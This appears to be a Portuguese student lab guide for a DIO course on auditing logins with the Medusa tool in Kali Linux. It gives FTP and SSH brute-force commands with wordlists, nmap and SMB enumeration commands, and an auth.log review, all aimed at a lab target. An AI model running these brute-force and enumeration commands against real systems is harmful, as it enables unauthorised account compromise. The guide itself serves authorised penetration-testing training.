# Guia Prático — Medusa no Kali Linux

O **Medusa** é uma ferramenta modular de auditoria de login paralela e rápida, utilizada em testes de penetração autorizados para verificar a força de credenciais em serviços de rede.

---

## 1. Principais Parâmetros do Medusa

| Flag | Descrição |
| --- | --- |
| `-h <host>` | Endereço IP ou hostname do alvo no laboratório |
| `-u <user>` | Usuário único para teste |
| `-U <arquivo>` | Lista (*wordlist*) de usuários |
| `-p <senha>` | Senha única para teste |
| `-P <arquivo>` | Lista (*wordlist*) de senhas |
| `-M <módulo>` | Serviço/módulo alvo (ex.: `ssh`, `ftp`, `http`, `smbnt`) |
| `-t <threads>` | Número de conexões paralelas |
| `-f` | Interrompe a execução ao encontrar a primeira credencial válida |
| `-O <arquivo>` | Salva a saída em arquivo de log |

Para listar todos os módulos disponíveis no Kali Linux:

```bash
medusa -d
```

---

## 2. Verificação Prévia no Laboratório

Antes de executar o Medusa, confirme a conectividade e a porta ativa do alvo controlado:

```bash
ping -c 3 <IP_DO_ALVO>
nmap -sV -p 21,22,80 <IP_DO_ALVO>
```

---

## 3. Exemplos de Execução Controlada

### Exemplo A: Teste em Serviço FTP (usuário específico + wordlist reduzida)
```bash
medusa -h <IP_DO_ALVO> -u msfadmin -P wordlists/lab-passwords.txt -M ftp -t 4 -f
```

### Exemplo B: Teste em Serviço SSH (lista de usuários + lista de senhas)
```bash
medusa -h <IP_DO_ALVO> -U wordlists/lab-users.txt -P wordlists/lab-passwords.txt -M ssh -t 4 -f -O medusa-output-ssh.txt
```

> **Dica:** Comece com poucas *threads* (`-t 4`) para evitar travar serviços simples de laboratório e facilitar a leitura dos *logs*.

---

## 4. Análise de Logs no Alvo

Durante e após o teste, inspecione os registros de autenticação na máquina-alvo (exemplo em sistemas Debian/Ubuntu):

```bash
sudo tail -n 50 /var/log/auth.log
```

Observe:
- Quantidade elevada de eventos `Failed password` vindos do mesmo IP em poucos segundos.
- Nomes de usuário inexistentes (`Invalid user ...`).
- Horário exato de eventual `Accepted password`.

---

## 5. Modelo de Registro de Evidências (Para Entrega na DIO)

Documente aqui os resultados obtidos no seu ambiente:

- **Data do teste:** `2026-12-20`
- **IP do Kali (atacante):** `192.168.255.130`
- **IP do alvo (laboratório):** `192.168.255.128`
- **Serviço testado:** `nmap, http, SSH, FTP`
- **Comando executado:**
`nmap -sV -p 21,22,80,445,139 192.168.255.128 > nmap_output.txt`
`echo -e "user/nmsfadmin/nadmin/nroot" >  lab-users.txt`
`echo -e "123456/npassword/nqwerty/nmsfadmin" >  lab-passwords.txt`
`nmap -sV -p 21,22,80,445,139 192.168.255.128`
`medusa -h 192.168.255.128 -u msfadmin -P lab-passwords.txt -M ftp -t 4 -f -O medusa-output-ftp.txt`
`medusa -h 192.168.255.128 -U lab-users.txt -P lab-passwords.txt -M ssh -t 4 -f -O medusa-output-ssh.txt`
`smbclient -L //192.168.255.128 -U msfadmin`
`enum4linux -a 192.168.255.128 | tee enum4.output.txt`
- **Evidência nos logs:** pastas `docs/` e `images/`

